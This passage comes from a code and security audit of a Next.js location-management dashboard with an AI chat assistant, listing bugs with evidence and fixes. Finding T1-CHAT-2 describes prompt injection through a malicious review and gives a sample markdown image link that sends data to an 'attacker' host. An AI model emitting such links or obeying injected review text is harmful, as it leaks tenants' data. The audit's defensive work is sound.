- Confidence: confirmed (action path); page-execution part needs verification.

#### T1-LOC-2 · medium · Overview starts a Google performance fetch for any location UUID before ownership is checked

- File: `[id]/overview/page.tsx:76-89`; `app/data/overview.ts:33-72`
- Evidence: `const performance = getOverviewPerformance(locationId);` runs before `getLocation(locationId)` is awaited. `getOverviewPerformance` has no auth/ownership check (comment: "No auth check needed here — caller (page.tsx) already verifies via getLocation" — false, the call starts first). It calls `getPerformanceComparison` → `getLocationPerformance` (lib/google/performance-service.ts:64+), which on cache miss/expiry loads the location's Google account, gets/refreshes its access token and calls Google, writing cache rows.
- Impact: any logged-in user who knows another tenant's location UUID can, by opening `/dashboard/locations/<uuid>/overview`, make the server spend the victim account's Google API calls/quota and refresh its token. No data is returned (page then calls `notFound()`), so no leak. UUIDs are not guessable, which limits it. If the promise rejects it is never awaited (but the function catches internally).
- Fix: verify ownership first (await `getLocation` then start `getOverviewPerformance`), or add the `getCachedAuth` + `profileId` join inside `getOverviewPerformance` like the other loaders.
- Confidence: confirmed.

#### T1-LOC-3 · medium · Insights refresh fires two forced Google fetches in parallel, then a third server re-render; no server rate limit on `forceRefresh`

- File: `[id]/insights/_hooks/use-insights-state.ts:140-170`
- Evidence: `Promise.all([getQuickStats({... forceRefresh: true} as ...), getInsightsPerformance({... forceRefresh: true})])` — both actions call `getPerformanceComparison(..., { forceRefresh: true })` for the same windows (app/actions/insights.ts:138-247), each bypassing cache (`performance-service.ts:78`) and hitting Google for current + previous windows, concurrently writing the same cache rows. Then `router.refresh()` re-runs `getLocationInsights` on the server. Only throttle is client-side `useThrottledAction(…, 2000)`; no server rate limit (grep for rateLimit in insights action/safe-action: none).
- Impact: each click = ~4–6 Google Performance API calls instead of 2–3; a script calling the action with `forceRefresh: true` can burn the shared Google project quota for all tenants.
- Fix: one action returning both stats and performance (stats are derivable from the same comparison, as `getLocationInsights` already does), or only one call forces refresh; add a per-user/location server rate limit (e.g. 1 forced refresh per location per N minutes) inside the action.
- Confidence: confirmed (code); quota numbers not measured.

#### T1-LOC-4 · medium · Changing the period computes the same data up to three times

- File: `[id]/insights/_hooks/use-insights-state.ts:198-260`, `[id]/insights/_components/performance/performance-section.tsx:119-172`, `[id]/insights/page.tsx:228-242`
- Evidence: `handlePeriodChange` → `router.replace(?period=…)`. Because the page reads `searchParams.period`, the server re-renders `InsightsDataFetcher` (getLocationInsights → getPerformanceComparison, plus facts, audit, profile texts). Client state ignores the new `initialData` (useState initial values), and the client separately calls `getQuickStats` (hook effect) and `getInsightsPerformance` (PerformanceSection effect) for the same period.
- Impact: 3 comparisons (each 2–3 cache/Google reads) plus audit/facts queries per period switch; slower UI and wasted Google calls on cache misses.
- Fix: either drive the period purely from the server (key the client on period and use `initialData`) or stop the server re-render (use `window.history.replaceState` / shallow URL update) and fetch once on the client with a single action.
- Confidence: confirmed by reading code paths.

#### T1-LOC-5 · low · Abort/timeout logic in insights does nothing; a timed-out refresh fails silently

- File: `[id]/insights/_hooks/use-insights-state.ts:111-195`; same pattern `performance-section.tsx:121-171`
- Evidence: `AbortController`s are created and aborted on timeout/unmount but the signal is never passed to the server actions. `catch (error) { if (error.name === "AbortError") … toast(request_timeout) }` can never trigger. After 30s `controller.abort()` only sets the flag; when the response arrives `if (controller.signal.aborted …) return;` drops it with no toast, and the result is discarded even if successful.
- Impact: misleading code; slow refreshes (>30s) end with spinner stopping and no message/no data.
- Fix: remove the dead abort/timeout code, or race the action promise against a timeout and show `request_timeout`.
- Confidence: confirmed.

#### T1-LOC-6 · low · Search keywords "Try again" button does not retry

- File: `[id]/insights/_components/performance/search-keywords-card.tsx:95-104`; `keywords/use-search-keywords.ts:198-243`
- Evidence: retry does `setSelectedMonth(null); setError(null);`. The fetch effect depends on `[locationId, selectedMonth, failedLoadMsg]`. Default `selectedMonth` is already `null`, so React bails out, no refetch happens; error is cleared and `data` is `null` → card shows "no search keywords" empty state.
- Impact: after a transient failure on the default month the user cannot retry without reloading and is told there are no keywords (false statement).
- Fix: add a `retryKey` state to the effect deps and bump it on retry.
- Confidence: confirmed.

#### T1-LOC-7 · low · Non-UUID `?suggestion=` crashes the Posts tab

- File: `[id]/posts/page.tsx:63-70,107`; `app/data/posts.ts:221-270`
- Evidence: `suggestionId={resolvedSearchParams.suggestion}` is passed unvalidated to `getPendingSuggestions(locationId, includeId)`, which runs `eq(suggestedPosts.id, includeId)`; `suggested_posts.id` is `uuid` (lib/db/schema.ts:859). Postgres raises 22P02 for a non-UUID → `Promise.all` rejects → error boundary.
- Impact: a mistyped/truncated link (`?suggestion=abc`) breaks the whole Posts tab.
- Fix: `isValidUUID(includeId)` before the extra query (or in page.tsx).
- Confidence: confirmed by code + schema (not reproduced live).

#### T1-LOC-8 · low · Composer does not validate image URL and offer redeem URL; server accepts any string / non-https

- File: `[id]/posts/_components/post-composer/image-picker.tsx:34-40`, `[id]/posts/_components/post-type-fields.tsx:294-306`, `[id]/posts/posts-client.tsx:140-161`; server schema `app/actions/posts.ts:97,119`
- Evidence: custom image URL is applied after only `trim()`; `redeemOnlineUrl` has no client check; `isHttpsUrl` (lib/posts/post-cta.ts) exists and is used for CTA only. Server: `imageUrl: z.string().trim().optional().nullable()` (no URL/https check), `redeemOnlineUrl: z.string().url()` (accepts `http:`/`javascript:`). Coupon code has no client maxLength (server max 58 → raw Zod error).
- Impact: users get raw Google/Zod errors after confirming publish; non-https links can be stored and later rendered as links. Not an XSS on our side (React 19 blocks `javascript:` hrefs).
- Fix: validate with `isHttpsUrl` on client (disable Publish with a message) and enforce https URLs server-side for `imageUrl` and `redeemOnlineUrl`; add `maxLength={58}` on coupon.
- Confidence: confirmed.

#### T1-LOC-9 · low · Hydration mismatches from locale/time-zone dependent rendering in client components

- File: `[id]/posts/_components/post-item.tsx:170-176`; `[id]/insights/_hooks/use-insights-state.ts:91-93` + `_components/stats-cards.tsx:67-72`
- Evidence: `toLocaleDateString(undefined, …)` uses the server's default locale/UTC on SSR and the browser's locale/time zone on hydration (also ignores the app locale; Arabic UI gets browser-locale dates). `useState(initialStats ? new Date() : null)` + `toLocaleTimeString` renders server time on SSR and a different client time.
- Impact: React hydration warnings and dates that can be off by a day; wrong-language dates.
- Fix: use next-intl `useFormatter().dateTime` with the app time zone (as posts-side-column.tsx does); set `lastStatsUpdatedAt` in an effect or pass the server timestamp.
- Confidence: confirmed by code; mismatch not observed live.

#### T1-LOC-10 · low · Keyword pagination can land on an empty page after hiding/retagging

- File: `[id]/insights/_components/performance/keywords/use-search-keywords.ts:279-290`, `keyword-list.tsx:141-165`
- Evidence: `currentPage` resets only on `[tagFilter, showHidden]`. Hiding the only keyword on the last page shrinks `totalPages` while `currentPage` stays → `paginatedKeywords` is empty, list blank, counter shows e.g. "3 / 2".
- Fix: clamp `currentPage` to `Math.max(0, totalPages - 1)` when `totalPages` changes.
- Confidence: confirmed.

#### T1-LOC-11 · low · A DB error in the insights loader shows 404 instead of an error

- File: `[id]/insights/page.tsx:148-176`; `app/data/insights.ts:83-240`
- Evidence: `getLocationInsights` catches every exception and returns `null`; the page treats `null` as "not found" and calls `notFound()` even after it re-confirms ownership (line 174).
- Impact: transient DB failures look like "location not found" to an owner; error boundary/logging never fires at page level.
- Fix: return a distinct error result (or rethrow) from the loader; only `notFound()` when ownership fails.
- Confidence: confirmed.

#### T1-LOC-12 · low · `?suggestion=` in the URL refills the composer whenever the server data refreshes, overwriting the draft

- File: `[id]/posts/posts-client.tsx:97-106`
- Evidence: effect deps `[urlSuggestionId, pendingSuggestions]`. `publishPost`/`deletePost` call `revalidatePostPaths` (app/actions/posts.ts:44-48) → new `pendingSuggestions` array identity → if suggestion X is still pending, `setSummary(match.content)` replaces whatever the user is typing.
- Fix: run the prefill once (ref flag) or remove the param from the URL after applying.
- Confidence: needs verification (that deletePost revalidates and suggestion X stays pending; read only publish path).

#### T1-LOC-13 · info · Defence-in-depth gaps on Insights page

- File: `[id]/insights/page.tsx:42-69,115-131`
- Evidence: `generateMetadata` does not validate the UUID before the DB query (non-UUID → Postgres 22P02 thrown in metadata). `accountRows` and `locationDetails` queries have no owner filter; they are only used after `getLocationInsights` (owner-scoped) returns non-null, so no leak today.
- Fix: `isValidUUID` in metadata; add the `profileId` join to the two queries.
- Confidence: confirmed (no exploitable leak).

#### T1-LOC-14 · info · Hardcoded English / raw error text

- `[id]/page.tsx:24-45`, `insights/page.tsx:53-85`, `posts/page.tsx:15-18`, `listings/page.tsx:13-16`, `overview/page.tsx:52-66`: metadata titles/descriptions hardcoded English (browser tab visible; rule: next-intl keys).
- `[id]/error.tsx:22-23,46` and `insights/_components/insights-error-boundary.tsx:126-135` show raw `error.message` (developer text, untranslated) for client errors.
- `performance-section.tsx:158` "Unknown error occurred" (stored, never shown); `keyword-row.tsx:181` "< 15"; insights-client.tsx:72 and insights-header.tsx:55 fallback "Location"; error boundary "Technical Details" (dev only).
- `search-keywords-card.tsx:42-43` wraps `t` with `as never` casts, disabling key type checks.
- `[id]/insights/_hooks/use-insights-state.ts:145` casts to add `forceRefresh` that the schema already accepts (dead cast).

#### T1-LOC-15 · info · Posts quota counters/limit not decremented locally after publish

- File: `[id]/posts/posts-client.tsx:255-291`
- Evidence: `postsRemaining` comes from props; refreshed only through `revalidatePath` round-trip. Server `assertQuota` then `recordPostPublish` after the Google call (app/actions/posts.ts:147-160) is check-then-act: two concurrent publishes (two tabs) can both pass at the last remaining slot. Client double-submit is prevented (confirm dialog + `isPublishing` guard + disabled button).
- Fix: reserve quota atomically in the action (outside LOC scope — app/actions owner).
- Confidence: needs verification (actions file owned by another part).

## LOC · Verified OK

- `[id]/layout.tsx` verifies server-side that the location belongs to the logged-in user: `getLocation` (app/data/locations.ts:451-507) validates UUID, requires `getCachedAuth`, and joins `locations → google_accounts` with `googleAccounts.profileId = uid`; not owned → `notFound()`. But children do NOT rely on it (layouts don't re-run on tab navigation and pages render independently) — every child page re-verifies through its own loaders (see next bullets), except T1-LOC-2.
- Owner-scoped loaders used by child pages: `getLocationInsights`, `getOverviewFacts`, `getLocationAudit`, `getKeywordProfileTexts`, `getLocationPosts`, `getPostImageChoices`, `getPendingSuggestions` (verifyUserLocation), `getAssistantReport` (UUID check + ownedBy), `getOverviewHubData`, `getLocationReviewStats`, `getLocationListings` — all join on `googleAccounts.profileId = userId`. Queries are bounded (posts 100, photos 30, suggestions 5).
- Actions called from these tabs check ownership: `getQuickStats`/`getInsightsPerformance`/`getSearchKeywordsAction` (local owner check), `get/saveKeywordPreferencesAction` (helpers.verifyLocationOwnership, arrays bounded), `publishPost`/`deletePost` (helpers + `assertQuota` postsPerMonth), `generatePostDraft`/`improvePostDraft` (`assertQuota` aiPostWritesPerMonth), `setListingStatusAction` (helpers + normalizeListingUrl + revalidate).
- CTA URL: client requires https (`isHttpsUrl`) and server `callToActionSchema` enforces https for non-CALL.
- Post publish/delete: confirm dialogs, `isPublishing`/`deletingPostId` guards, buttons disabled — no client double submit.
- Percent change on zero: TrendBadge/Change render "—" for `null`/non-finite (no fake 0%); previous-period windows are computed in `getPerformanceComparison` from the last complete Google date (passed previous dates are ignored, so the caller-side date math is harmless). Open/closed status uses Asia/Dubai (`getCurrentHoursStatus`).
- Effects cleanup: keyword fetch, keyword prefs fetch, stats fetch and PerformanceSection use `mounted`/`cancelled` flags; no leaking intervals. (Minor: post-item copy `setTimeout` not cleared.)
- `mapsUri` passed through `sanitizeUrl`; listing saved URL through `sanitizeUrl`; external links use `rel="noopener noreferrer"`. No `dangerouslySetInnerHTML`, no `console.log`, no `any` in these files.
- `/dashboard/` disallowed in `app/robots.ts`. Old tabs attributes/audit/media are plain redirects to Profile.
- CSV export contains only numeric/date data.

## LOC · Files reviewed

- [id]/layout.tsx — 134 lines — read fully
- [id]/page.tsx — 60 lines — read fully
- [id]/error.tsx — 73 lines — read fully
- [id]/loading.tsx — 125 lines — read fully
- [id]/attributes/page.tsx — 13 lines — read fully
- [id]/audit/page.tsx — 13 lines — read fully
- [id]/media/page.tsx — 13 lines — read fully
- [id]/insights/page.tsx — 243 lines — read fully
- [id]/insights/insights-client.tsx — 190 lines — read fully
- [id]/insights/error.tsx — 74 lines — read fully
- [id]/insights/loading.tsx — 60 lines — read fully
- [id]/insights/\_hooks/use-insights-state.ts — 283 lines — read fully
- [id]/insights/\_components/index.ts — 9 lines — read fully
- [id]/insights/\_components/insights-header.tsx — 115 lines — read fully
- [id]/insights/\_components/insights-error-boundary.tsx — 240 lines — read fully
- [id]/insights/\_components/performance-verdict-card.tsx — 72 lines — read fully
- [id]/insights/\_components/stats-cards.tsx — 278 lines — read fully
- [id]/insights/\_components/shared/export-menu.tsx — 121 lines — read fully
- [id]/insights/\_components/stats-cards/animated-number.tsx — 42 lines — read fully
- [id]/insights/\_components/stats-cards/trend-badge.tsx — 63 lines — read fully
- [id]/insights/\_components/stats-cards/drop-reason.tsx — 30 lines — read fully
- [id]/insights/\_components/stats-cards/stat-card-placeholder.tsx — 40 lines — read fully
- [id]/insights/\_components/stats-cards/stat-card-skeleton.tsx — 22 lines — read fully
- [id]/insights/\_components/performance/index.ts — 4 lines — read fully
- [id]/insights/\_components/performance/performance-section.tsx — 229 lines — read fully
- [id]/insights/\_components/performance/trends-card.tsx — 62 lines — read fully
- [id]/insights/\_components/performance/where-found-card.tsx — 114 lines — read fully
- [id]/insights/\_components/performance/performance-chart.tsx — 156 lines — read fully
- [id]/insights/\_components/performance/actions-chart.tsx — 138 lines — read fully
- [id]/insights/\_components/performance/chart-tooltip.tsx — 96 lines — read fully
- [id]/insights/\_components/performance/search-keywords-card.tsx — 219 lines — read fully
- [id]/insights/\_components/performance/keywords/use-search-keywords.ts — 362 lines — read fully
- [id]/insights/\_components/performance/keywords/keyword-storage.ts — 86 lines — read fully
- [id]/insights/\_components/performance/keywords/types.ts — 46 lines — read fully
- [id]/insights/\_components/performance/keywords/keyword-row.tsx — 301 lines — read fully
- [id]/insights/\_components/performance/keywords/keyword-list.tsx — 180 lines — read fully
- [id]/insights/\_components/performance/keywords/keyword-skeleton.tsx — 43 lines — read fully
- [id]/insights/\_components/performance/keywords/keyword-month-picker.tsx — 91 lines — read fully
- [id]/insights/\_components/performance/keywords/hide-keyword-dialog.tsx — 50 lines — read fully
- [id]/insights/\_components/performance/keywords/keyword-profile-status.tsx — 39 lines — read fully
- [id]/insights/\_components/performance/keywords/keyword-filters.tsx — 109 lines — read fully
- [id]/posts/page.tsx — 113 lines — read fully
- [id]/posts/posts-client.tsx — 313 lines — read fully
- [id]/posts/loading.tsx — 77 lines — read fully
- [id]/posts/\_components/posts-side-column.tsx — 69 lines — read fully
- [id]/posts/\_components/ai-writer.tsx — 304 lines — read fully
- [id]/posts/\_components/posts-header.tsx — 136 lines — read fully
- [id]/posts/\_components/focus-post-text.ts — 8 lines — read fully
- [id]/posts/\_components/post-item.tsx — 348 lines — read fully
- [id]/posts/\_components/post-preview-card.tsx — 99 lines — read fully
- [id]/posts/\_components/post-list.tsx — 72 lines — read fully
- [id]/posts/\_components/post-type-fields.tsx — 340 lines — read fully
- [id]/posts/\_components/post-cta-badge.tsx — 37 lines — read fully
- [id]/posts/\_components/post-recency.ts — 23 lines — read fully
- [id]/posts/\_components/post-composer/idea-tiles.tsx — 145 lines — read fully
- [id]/posts/\_components/post-composer/image-picker.tsx — 161 lines — read fully
- [id]/posts/\_components/post-composer/post-composer.tsx — 248 lines — read fully
- [id]/posts/\_components/post-composer/cta-fields.tsx — 89 lines — read fully
- [id]/posts/\_components/post-composer/publish-footer.tsx — 97 lines — read fully
- [id]/posts/\_components/post-composer/post-summary-field.tsx — 53 lines — read fully
- [id]/posts/\_components/post-composer/composer-section.tsx — 35 lines — read fully
- [id]/overview/page.tsx — 204 lines — read fully
- [id]/overview/\_components/assistant-card.tsx — 66 lines — read fully
- [id]/overview/\_components/metric-reasons.ts — 46 lines — read fully
- [id]/overview/\_components/audit-card.tsx — 81 lines — read fully
- [id]/overview/\_components/overview-card.tsx — 93 lines — read fully
- [id]/overview/\_components/performance-chart.tsx — 88 lines — read fully
- [id]/overview/\_components/performance-card.tsx — 122 lines — read fully
- [id]/overview/\_components/profile-card.tsx — 67 lines — read fully
- [id]/overview/\_components/skeletons.tsx — 62 lines — read fully
- [id]/overview/\_components/reviews-card.tsx — 104 lines — read fully
- [id]/overview/\_components/cover-banner.tsx — 66 lines — read fully
- [id]/overview/\_components/overview-header.tsx — 118 lines — read fully
- [id]/overview/\_components/posts-card.tsx — 64 lines — read fully
- [id]/overview/\_components/hub-slots.tsx — 73 lines — read fully
- [id]/listings/loading.tsx — 25 lines — read fully
- [id]/listings/page.tsx — 64 lines — read fully
- [id]/listings/\_components/listing-row.tsx — 193 lines — read fully
- [id]/listings/\_components/listings-client.tsx — 111 lines — read fully
- [id]/listings/\_components/listing-details-card.tsx — 89 lines — read fully

## LOC · Could not verify

- Whether Next.js 16 actually executes the child page's server code when the layout renders the paused card instead of `children` (T1-LOC-1 second half) — needs a live request with logging.
- Live hydration warnings (T1-LOC-9) and Posts crash on bad `?suggestion=` (T1-LOC-7) were not reproduced in a browser; derived from code and DB schema.
- Quota TOCTOU in `publishPost` / AI writes (T1-LOC-15) and Google project quota impact (T1-LOC-3) belong to app/actions and lib/google; not load-tested.
- `next.config` remotePatterns for `next/image` with Google cover/logo hosts (cover-banner.tsx, image-picker.tsx library images) not checked.

# Part CHAT

# CHAT part audit — app/(dashboard)/dashboard/locations/[id]/{\_components,\_hooks,assistant,settings}

Commit cfb4b8e6. Paths below are relative to `app/(dashboard)/dashboard/locations/[id]/` unless they start with `app/`, `lib/` or `next.config`.

## CHAT · Findings

#### T1-CHAT-1 · medium · Approval is not bound to the tool call: the same Google write can run twice

- File: `_components/chat/tool-ui/action-approval-card.tsx:172-199`, `_components/chat/tool-ui/reply-approval-card.tsx:70-107`, `assistant/assistant-client.tsx:226-260`
- Evidence: after `await onApprove(...)` succeeds the card only fires `void markToolCallResolvedAction({ chatId, toolCallId, status: "approved" })` (result ignored, no await, no error handling). The "approved" state lives in local `useState`. `executeApprovedAgentToolAction` (`app/actions/agent-tool-actions.ts:155`) takes only `{ action, payload }` — grep finds no `toolCallId`/`chatId` in that file — so the server never checks whether this proposal was already executed. Same for `postReply({ reviewId, replyText })`.
- Impact: if the mark call fails (network, permission, the message row not yet persisted) or the user has the chat open in two tabs, reloading shows the Approve button again (`resolution` comes from the DB, `tool-parts.ts:40-53`) and a second click publishes a duplicate GBP post / re-sends a profile update / re-posts a reply. Duplicate public Google posts are visible to customers.
- Fix: pass `chatId` + `toolCallId` to `executeApprovedAgentToolAction` (and the reply path), and in one transaction check the stored resolution is empty, execute, then write the resolution server-side; reject if already resolved. Drop the client-side fire-and-forget mark.
- Confidence: confirmed (code path); duplicate on reload not reproduced live.

#### T1-CHAT-2 · medium · AI markdown renders images from any URL (prompt-injection exfiltration channel)

- File: `_components/chat/markdown-renderer.tsx:72-187`
- Evidence: `ReactMarkdown` gets custom `a`, `p`, `code`… but no `img` override and no `disallowedElements`/`urlTransform`. react-markdown v10 (`package.json:142`) renders `![x](https://host/…)` as `<img src>` for http(s). Repo has no Content-Security-Policy (grep `Content-Security-Policy` / `img-src` outside node_modules: no hits).
- Impact: review text and other Google data flow into the model (reviews tools). A malicious review can instruct the model to emit `![](https://attacker/?d=<other reviews / brand DNA / phone>)`; the browser fetches it as soon as the reply renders, leaking tenant data and the user's IP without a click. Links are safe (CHAT verified), images are not.
- Fix: add `img: () => null` (or render the alt text) to the `components` map, or `disallowedElements={["img"]}`; longer term add a CSP `img-src` allow-list.
- Confidence: confirmed (renderer code); exfil not reproduced live.

#### T1-CHAT-3 · medium · Double send while the first send is still creating the chat

- File: `_hooks/use-chat-management.ts:553-575` (and `638-651`), `_components/chat/chat-interface.tsx:185-191`
- Evidence: the only guard is `if (!hasValue(messageToSend) || isLoading) return;`. `isLoading` is `status === "streaming" || "submitted"` and only flips after `sendMessage` starts, but before that the function awaits `ensureChatId()` (a `createChatAction` round trip) and possibly `loadChatHistory`. `setInput("")` also runs only after those awaits. A second Enter / click in that window passes the guard, sees `currentChatIdRef.current === null`, creates a second chat row and sends the same message again.
- Impact: duplicate chats and two AI calls charged to the monthly chat quota for one message; on a new chat this happens on every fast double Enter.
- Fix: a `sendingRef` set synchronously at the top of `handleSend`/`handleSuggestedPrompt` (cleared in `finally`), and clear the input before the first await. Also dedupe the two near-identical functions (lines 553-626 and 638-702) into one.
- Confidence: confirmed by reading; not reproduced live.

#### T1-CHAT-4 · medium · No way to stop a streaming answer; stream keeps running after leaving the page

- File: `_hooks/use-chat-management.ts:226-233`, `_components/chat/chat-composer.tsx:89-107`
- Evidence: `useChat` returns `stop`, but the hook never destructures or calls it (grep `stop` in the hook: none). The composer's button is disabled while `isLoading` (spinner only). `node_modules/@ai-sdk/react/dist/index.mjs:150-240`: `useChat` keeps the `Chat` in a ref and has no unmount cleanup that aborts the request.
- Impact: a long tool-heavy answer cannot be cancelled (input stays disabled); navigating to another tab leaves the fetch and server-side model/tool work running, still costing tokens.
- Fix: expose `stop` from the hook, show a Stop button while `isLoading`, and `useEffect(() => () => stop(), [stop])` for unmount.
- Confidence: confirmed (code); server continuing after client abort depends on the /api/chat route (other part).

#### T1-CHAT-5 · low · Server/English text shown raw in the assistant and settings UI

- File / Evidence:
  - `_components/chat/tool-result-renderer.tsx:283-287` — approval card description is `data.message` from the tool, which is English (`lib/ai/tools/posts.ts:120` "Post preview ready. Review the preview and approve…", `lib/ai/tools/profile.ts:186`).
  - `assistant/use-assistant-reports.ts:99,116` — `toast.error(result.error ?? …)`; `deleteReportAction` throws `new UserFacingError("Report not found")` (`app/actions/assistant-reports/index.ts:83,89`).
  - `settings/_components/brand-dna/faq-tab.tsx:93` `toast.success(data.message)` → `"Generated N FAQ entries"` (`app/actions/knowledge-base.ts:1415`); `:101,137,158,174` raw `result.error`.
  - `settings/_components/brand-dna/faq-tab.tsx:189` category label `"General"`; `faq-item.tsx:83-84` `"Q: "` / `"A: "`; `tag-input.tsx:105` `aria-label={`Remove ${tag}`}`; `types.ts:14` Zod message `"Business type is required"` rendered at `business-tab.tsx:68-72`.
  - `location-sync-button.tsx:58-60`, `settings/settings-client.tsx:156-161` show `result.error` raw (may be an error code, not run through `isErrorCode`/`tErrors` as `assistant-client.tsx:177-183` does).
  - `assistant/page.tsx:131,137-138`, `settings/page.tsx:12-15` metadata titles hardcoded English.
- Impact: Arabic users see English fragments / error codes.
- Fix: map through `tErrors` like `assistant-client.getErrorMessage`, return message keys from tools/actions, add the missing keys to `messages/en.json` + `ar.json`.
- Confidence: confirmed.

#### T1-CHAT-6 · low · Dead `t.has(...) ? t(...) : "English"` fallbacks

- File: `settings/_components/brand-dna/use-brand-dna-form.ts:172-174`, `brand-dna-editor.tsx:67-69`, `business-tab.tsx:32-40`, `faq-delete-dialog.tsx:31-37`
- Evidence: keys `toast_fix_highlighted_field`, `ai_explanation`, `contact_phone_note`, `support_phone_desc`, `contact_email_note` exist in both `messages/en.json` and `ar.json` (checked with node); the English branches never run.
- Fix: call `t(key)` directly and delete the fallbacks.
- Confidence: confirmed for those 5 keys; `dialog_delete_faq_*` not checked.

#### T1-CHAT-7 · low · FAQ add/edit lose the user's text on failure and allow double submit

- File: `settings/_components/brand-dna/faq-add-form.tsx:31-34,76`, `faq-item.tsx:31-39`, `faq-tab.tsx:110-163`
- Evidence: `handleAddEntry`/`handleUpdateEntry` catch every failure and resolve normally, so `FaqAddForm.handleAdd` always clears the fields and `FaqItem.handleSave` always leaves edit mode. The Add button has no pending/disabled state.
- Impact: on a failed save the typed Q/A is gone; double click adds the entry twice.
- Fix: return a boolean (or rethrow) and only reset on success; disable the button while pending.
- Confidence: confirmed.

#### T1-CHAT-8 · low · Brand DNA form: invalid email gives no visible field error

- File: `settings/_components/brand-dna/business-tab.tsx:104-116`, `use-brand-dna-form.ts:163-176`
- Evidence: only `errors.businessType` is rendered; `contactEmail` has `.email()` in `types.ts:20-25` but no error element, so an invalid email switches to the tab and toasts "fix the highlighted field" with nothing highlighted.
- Fix: render `form.formState.errors.contactEmail` (translated) under the input, same for other validated fields.
- Confidence: confirmed.

#### T1-CHAT-9 · low · Remove-location dialog closes immediately; specific error discarded

- File: `settings/settings-client.tsx:176-193,366-379,347-360`
- Evidence: `AlertDialogAction onClick={() => void handleRemoveLocation()}` without `e.preventDefault()` (contrast `delete-report-dialog.tsx:63-66`), so the dialog closes and the "removing" spinner is never seen. The `catch {}` throws away the message built at 181-185 and always shows `failed_to_remove`. `<ul>` is nested inside `AlertDialogDescription` (renders a `<p>`) — invalid HTML / hydration warning.
- Fix: preventDefault and close on success; `catch (e)` show `e.message`; use `asChild` with a `<div>` for the description.
- Confidence: confirmed (`components/ui/alert-dialog.tsx:119-127` wraps Radix `AlertDialogPrimitive.Description`, which renders a `<p>` by default).

#### T1-CHAT-10 · low · `motion(Card)` created inside render

- File: `_components/chat/tool-ui/location-health-card.tsx:124`
- Evidence: `const MotionCard = motion(Card);` inside the component body → a new component type every render, so React unmounts/remounts the card (animation replays, state lost) on every parent re-render, e.g. each streamed token of a later message.
- Fix: hoist to module scope (`const MotionCard = motion.create(Card)`).
- Confidence: confirmed.

#### T1-CHAT-11 · low · Small render bugs in tool cards

- File: `_components/chat/tool-ui/urgent-alerts-card.tsx:87-90` — `alert.reviewerName?.trim() !== ""` is `true` when the name is `undefined`, so it renders nothing instead of `anonymous_reviewer`.
- File: `_components/chat/tool-ui/location-health-card.tsx:160` — `{health.averageRating}` unformatted (e.g. `4.333333`), elsewhere `.toFixed(1)`.
- File: `_components/chat/tool-parts.ts:118-142` + `chat-interface.tsx:162-165` — `hasPendingApproval` only reads the persisted `resolution`; after approving in-session the card's local state changes but the message part does not, so the composer stays in "approval pending" styling until reload.
- Fix: `(alert.reviewerName ?? "").trim() !== ""`; `toFixed(1)`; lift resolution into message state (or setMessages on approve).
- Confidence: confirmed.

#### T1-CHAT-12 · info · Size / convention

- `_hooks/use-chat-management.ts` is 762 lines (rule: never above 400; split chat-list, history and send into separate hooks). `handleSend` ~73 lines and `handleSuggestedPrompt` ~64 lines exceed the 50-line function rule and duplicate each other.
- `settings/_components/brand-dna/voice-tab.tsx:38` raw colour `text-purple-500` instead of a token.
- `_hooks/use-chat-management.ts:705-721` scroll listener effect has `[]` deps; works only because `ChatInterface` always renders the `scrollRef` div on mount (verified `chat-interface.tsx:318-337`) — fragile if that changes.
- `settings/page.tsx:28-35` runs an unscoped `googleAccounts`⋈`locations` status query by `locationId` (no user filter); harmless today because the `[id]/layout.tsx:46-59` UUID + `getLocation` ownership gate and `getLocationSettings` (user-scoped) decide what renders, but it should be scoped or moved into `getLocationSettings`.

## CHAT · Verified OK

- Markdown links: `resolveMarkdownHref` (`lib/agent/markdown-links.ts`) runs every href through `sanitizeUrl` (DOMPurify + blocked `javascript:`/`data:`/`vbscript:`/`file:`/`blob:`), returns null → rendered as plain span. External links get `target="_blank" rel="noopener noreferrer"` (`markdown-renderer.tsx:139-147`); same for `CheckLink` (`schema-report-body.tsx:72-77`). No `dangerouslySetInnerHTML`, no `console.*`, no `any` in any file of this part (grep).
- AI write tools never write directly: `create_post`, `update_profile_field`, `update_brand_dna`, `add/update_knowledge_entry`, `update_location_attributes`, `remember_preference`, `sync_reviews_from_google`, `toggle_auto_reply_setting` all return `requiresConfirmation: true` + `confirmationData` (`lib/ai/tools/*.ts`); execution happens only via the Approve button → `executeApprovedAgentToolAction`, which re-validates with a Zod discriminated union and calls `verifyLocationOwnership` per action (`app/actions/agent-tool-actions.ts:69,161-519`). Reply cards post only on click through `postReply`.
- Auto-reply toggle (only reachable from chat approval; the settings page has no auto-reply toggle): `assertFeature(user.id, "autoReply")` when enabling (`agent-tool-actions.ts:268-270`); posts `assertQuota(user.id, "postsPerMonth")` (`:169`); `remember_preference` `assertFeature("aiLearning")` (`:348`).
- Create-post approval preview: `confirmationData` and `preview` are built from the same validated input in tool code (`lib/ai/tools/posts.ts:94-117`), so what is shown is what is published; preview images render only for `https://*.googleusercontent.com` (`action-approval-card.tsx:98-105`).
- Reports ownership: `getAssistantReports`/`getAssistantReport` filter by report `userId`, location id, and `googleAccounts.profileId = userId` (`app/data/assistant-reports.ts:36-42`); `deleteReportAction` checks `assistantReports.userId` + `verifyLocationOwnership(..., {allowNotLive:true})` and deletes with the user filter (`app/actions/assistant-reports/index.ts:70-103`). `?report=` id is UUID-validated.
- `assistant/page.tsx`: `getLocation` (`app/data/locations.ts:451-480`) checks UUID, auth and ownership via `googleAccounts.profileId` join before any stats query; independent queries run in `Promise.all`.
- `markToolCallResolvedAction` checks `chats.userId = user.id` before touching messages (`app/actions/chat.ts:314-328`).
- `getLocationSettings` is scoped to `googleAccounts.profileId = userId` (`app/data/settings.ts:110-115`); knowledge-base actions verify dna/entry ownership by profileId (`app/actions/knowledge-base.ts:63-100,119,169,236,307,1223,1441`). `autoGenerateFAQ` is template-based (no AI cost).
- `?prompt=` is length-capped (1000) and only fills the composer, never auto-sends (`prompt-param.ts`, `assistant-client.tsx:132-141`).
- JSON-LD copy code escapes `<` (`lib/assistant/reports/local-business-schema.ts:229`) and is shown as text in `<code>`; `events` is `.min(1)` so `events[0]` in `event-schema-report-body.tsx:66` is safe.
- Effects with listeners clean up: tabs-navigation scroll + ResizeObserver, use-chat-management scroll listener, CopyCodeButton timer. History loads use a request-id guard against stale responses (`use-chat-management.ts:284-326`).
- Dashboard links via `next/link` are fine: `localizePath` leaves non-public (dashboard) paths unchanged (`lib/i18n/site-locale.ts:52-72`).

## CHAT · Files reviewed

- app/(dashboard)/dashboard/locations/[id]/\_components/chat/action-plan-report-body.tsx — 161 lines — read fully
